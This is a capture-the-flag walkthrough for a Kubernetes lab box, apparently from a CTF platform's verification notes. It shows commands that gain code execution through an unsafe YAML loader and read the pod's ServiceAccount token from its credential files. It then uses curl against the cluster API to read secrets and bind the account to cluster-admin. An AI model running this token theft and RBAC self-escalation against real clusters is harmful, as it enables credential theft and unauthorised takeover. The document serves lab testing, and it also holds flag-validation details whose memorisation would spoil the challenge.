# Cloudbreak Pipeline — Clusterbreak — live-platform walkthrough

Fully verified 2026-12-18 against a real orchestrator-provisioned
instance on a real Kubernetes cluster (kubernetes backend): all 10
real flags obtained via genuine exploitation, including the real RBAC
self-escalation to `cluster-admin`, confirmed genuinely namespace-
scoped, no shortcuts. No bugs found — nothing needed fixing. (An
earlier pass in this environment could not test this box at all,
blocked on kubeconfig and container-image access to the test cluster
— both since resolved; this supersedes that earlier gap.)

```
curl http://<host>:<port>/          # Flag 1
curl http://<host>:<port>/docs      # Flag 2
curl http://<host>:<port>/about     # Flag 3

# A malformed YAML body's verbose error confirms the real, non-safe
# loader in use:
POST /api/preview  "{bad: [yaml"     # 400, note names yaml.Loader -> Flag 4

# Real RCE via a crafted !!python/object/apply: payload:
<RCE> cat /opt/app/data/rce-proof.txt     # Flag 5

# Steal the pod's own auto-mounted default ServiceAccount token:
<RCE> TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
<RCE> NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)

# The one Secret the narrow Role grants directly, confirming the
# stolen token authenticates against the real in-cluster API at all:
<RCE> curl -sk -H "Authorization: Bearer $TOKEN" \
        https://kubernetes.default.svc/api/v1/namespaces/$NS/secrets/nimbus-ops-canary
# -> decoded "value" = Flag 6

# The 4 "vault" Secrets are confirmed genuinely denied first (403)
# before escalating:
<RCE> curl -sk -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $TOKEN" \
        https://kubernetes.default.svc/api/v1/namespaces/$NS/secrets/nimbus-god-vault-1
# -> 403

# The real escalation: the narrow Role's own over-grant (create
# rolebindings + bind clusterroles, nothing else) lets the SAME
# stolen token create a RoleBinding in its own namespace against the
# built-in cluster-admin ClusterRole -- no new token needed, RBAC
# changes apply immediately:
<RCE> curl -sk -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
        https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1/namespaces/$NS/rolebindings \
        -d '{"apiVersion":"rbac.authorization.k8s.io/v1","kind":"RoleBinding",
             "metadata":{"name":"nimbus-selfpwn"},
             "subjects":[{"kind":"ServiceAccount","name":"default","namespace":"<ns>"}],
             "roleRef":{"apiGroup":"rbac.authorization.k8s.io","kind":"ClusterRole","name":"cluster-admin"}}'
# -> 201 Created

# Flags 7-10: the 4 vault Secrets, now readable only because of the
# self-escalation that just happened:
<RCE> curl -sk -H "Authorization: Bearer $TOKEN" .../secrets/nimbus-god-vault-1   # Flag (one of 7-10)
<RCE> ... nimbus-god-vault-2 / -3 / -4                                            # the other 3, any order

# The escalation stays genuinely namespace-scoped -- confirmed live:
# a DIFFERENT namespace's secrets (kube-system) remain 403 even after
# self-escalating to "cluster-admin" in this namespace.
<RCE> curl -sk -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $TOKEN" \
        https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets
# -> 403
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-god-clusterbreak:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`. Verified via
`tests/test_phase25_cloudbreak_god_clusterbreak.py` run for real
against a live k3s cluster (`KUBECONFIG` pointed at a readable copy of
the cluster's kubeconfig; the box's Docker-built image imported into
the cluster's own containerd store via `docker save | k3s ctr images
import -`, since k3s's containerd and the Docker daemon have separate
image stores on this host).
